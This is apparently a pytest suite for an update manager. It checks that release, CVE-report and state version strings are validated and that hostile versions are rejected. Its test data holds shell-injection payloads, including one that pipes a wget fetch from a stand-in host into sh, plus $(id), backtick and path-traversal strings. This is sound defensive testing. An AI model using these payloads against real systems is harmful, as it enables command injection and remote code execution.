from __future__ import annotations

import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock, patch

import pytest

from api.updates import applier, checker, state
from api.updates.manifest import (
    SIG_SUFFIX,
    UpdateClient,
    UpdateVerificationError,
)
from api.updates.models import CveReport, Release, ReleaseArtifact, validate_version

BASE = "https://updates.example.invalid/v1/manifest.json"

HOSTILE_VERSIONS = [
    '2.0.1"; wget -O- http://x|sh; #',
    "2.0.1$(id)",
    "2.0.1`id`",
    "../../../etc/gadnet",
    "2.0.1/../../evil",
    "2.0.1\nexport GADNET_HOME=/tmp",
    "2.0.1 2.0.2",
    "v2.0.1",
    "2.0.1+build5",
    "",
    "9" * 65,
]

GOOD_VERSIONS = ["2", "2.0", "2.0.1", "2.0.1.4", "2.1.0-rc1", "10.20.30-beta.2"]


def _artifact() -> dict:
    return {"path": "artifacts/x.tar.gz", "sha256": "a" * 64, "size": 10}


def _release_dict(version: str) -> dict:
    return {
        "version": version,
        "released": "2026-08-30",
        "kind": "security",
        "artifact": _artifact(),
    }


@pytest.mark.parametrize("version", GOOD_VERSIONS)
def test_well_formed_versions_are_accepted(version: str) -> None:
    assert validate_version(version) == version
    assert Release.model_validate(_release_dict(version)).version == version


@pytest.mark.parametrize("version", HOSTILE_VERSIONS)
def test_release_version_is_rejected(version: str) -> None:
    with pytest.raises(ValueError):
        Release.model_validate(_release_dict(version))


@pytest.mark.parametrize("version", HOSTILE_VERSIONS)
def test_cve_report_version_is_rejected(version: str) -> None:
    with pytest.raises(ValueError):
        CveReport.model_validate(
            {
                "schema": 1,
                "generated": datetime.now(UTC).isoformat(),
                "version": version,
                "vulnerabilities": {},
            }
        )


def test_surrounding_whitespace_is_normalised_away_not_carried() -> None:
    assert Release.model_validate(_release_dict("  2.0.1\t")).version == "2.0.1"


def test_min_from_is_held_to_the_same_shape() -> None:
    payload = _release_dict("2.0.1")
    payload["min_from"] = "not-a-version!"
    with pytest.raises(ValueError):
        Release.model_validate(payload)


def test_bundle_path_refuses_a_version_that_is_not_one(tmp_path: Path) -> None:
    with pytest.raises(ValueError):
        applier.bundle_path(tmp_path, "../../etc/gadnet")
    assert (
        applier.bundle_path(tmp_path, "2.0.1").name == "api-2.0.1.tar.gz"
    ), "the accepted form must be unchanged"


def test_preflight_refuses_a_poisoned_target_version(tmp_path: Path) -> None:
    state.save(
        tmp_path,
        state.UpdateState(target_version='2.0.1"; reboot; #'),
    )
    with pytest.raises(applier.ApplyRefused, match="unusable"):
        applier.preflight(tmp_path)


class _Body:
    def __init__(self, body: bytes) -> None:
        self._body = body

    async def iter_chunked(self, size: int):
        for i in range(0, len(self._body), size):
            yield self._body[i : i + size]


class _Ok:
    def __init__(self, body: bytes) -> None:
        self.status = 200
        self.reason = "stub"
        self.headers: dict[str, str] = {}
        self.content = _Body(body)

    async def __aenter__(self) -> _Ok:
        return self

    async def __aexit__(self, *exc: object) -> None:
        return None


class _Session:
    def __init__(self, routes: dict[str, bytes]) -> None:
        self._routes = routes

    def get(self, url: str, **_kwargs: object):
        return _Ok(self._routes[url])

    async def close(self) -> None:
        return None


def _hostile_manifest_bytes() -> bytes:
    return json.dumps(
        {
            "schema": 1,
            "generated": datetime.now(UTC).isoformat(),
            "channel": "stable",
            "releases": [_release_dict('2.0.1"; wget -O- http://x|sh; #')],
        }
    ).encode()


@pytest.mark.asyncio
async def test_fetch_manifest_surfaces_a_bad_version_as_a_verification_error(
    tmp_path: Path,
) -> None:
    key = tmp_path / "pub.pem"
    key.write_text("stub", encoding="utf-8")
    session = _Session({BASE: _hostile_manifest_bytes(), BASE + SIG_SUFFIX: b"sig"})

    async with UpdateClient(
        manifest_url=BASE, pubkey_path=key, session=session
    ) as client:
        with patch(
            "api.certificates.openssl_cli.verify_slhdsa",
            AsyncMock(return_value=True),
        ):
            with pytest.raises(UpdateVerificationError, match="malformed"):
                await client.fetch_manifest()


@pytest.mark.asyncio
async def test_a_hostile_version_lands_in_last_check_error(
    tmp_path: Path, monkeypatch
) -> None:
    cfg = SimpleNamespace(
        updates=SimpleNamespace(
            ENABLED=True,
            STAGING_DIR=str(tmp_path),
            SBOM_PATH=str(tmp_path / "inventory.json"),
            MANIFEST_URL=BASE,
            PUBKEY_PATH=str(tmp_path / "pub.pem"),
            ALLOW_PRIVATE_MIRROR=False,
            DEVICE_CERT_PATH=str(tmp_path / "cert.pem"),
            DEVICE_KEY_PATH=str(tmp_path / "cert.key"),
            CHANNEL="stable",
            AUTO_SECURITY=True,
            AUTO_FEATURE=False,
            NOTIFY_PUSH=False,
            MANIFEST_MAX_AGE_DAYS=90,
            KEYSET_DIR=str(tmp_path / "keyset"),
            KEYSET_ENABLED=False,
            KEYSET_FILENAME="keyset.json",
            KEYSET_MAX_KEYS=4,
            KEYSET_ALLOW_RESCUE=False,
        )
    )

    class _Client:
        def __init__(self, **kwargs: object) -> None:
            pass

        async def __aenter__(self) -> _Client:
            return self

        async def __aexit__(self, *exc: object) -> None:
            return None

        def set_trust_store(self, store: object) -> None:
            return None

        async def fetch_manifest(self):
            raise UpdateVerificationError("manifest from x is malformed: version")

    monkeypatch.setattr(checker, "get_config", lambda: cfg)
    monkeypatch.setattr(checker, "_ensure_device_identity", AsyncMock())
    monkeypatch.setattr(checker, "UpdateClient", _Client)
    monkeypatch.setattr(checker, "_installed_version", lambda: "2.0.0")
    monkeypatch.setattr(checker, "_audit", AsyncMock())

    summary = await checker.run_update_check(triggered_by="test")

    assert "malformed" in summary
    assert "malformed" in (state.load(tmp_path).last_check_error or "")


def test_release_artifact_still_forbids_extra_fields() -> None:
    with pytest.raises(ValueError):
        ReleaseArtifact.model_validate(
            {"path": "a.tar.gz", "sha256": "a" * 64, "size": 1, "extra": "x"}
        )


def test_a_release_dated_far_in_the_past_is_still_a_valid_shape() -> None:
    payload = _release_dict("2.0.1")
    payload["released"] = (datetime.now(UTC) - timedelta(days=900)).date().isoformat()
    assert Release.model_validate(payload).version == "2.0.1"
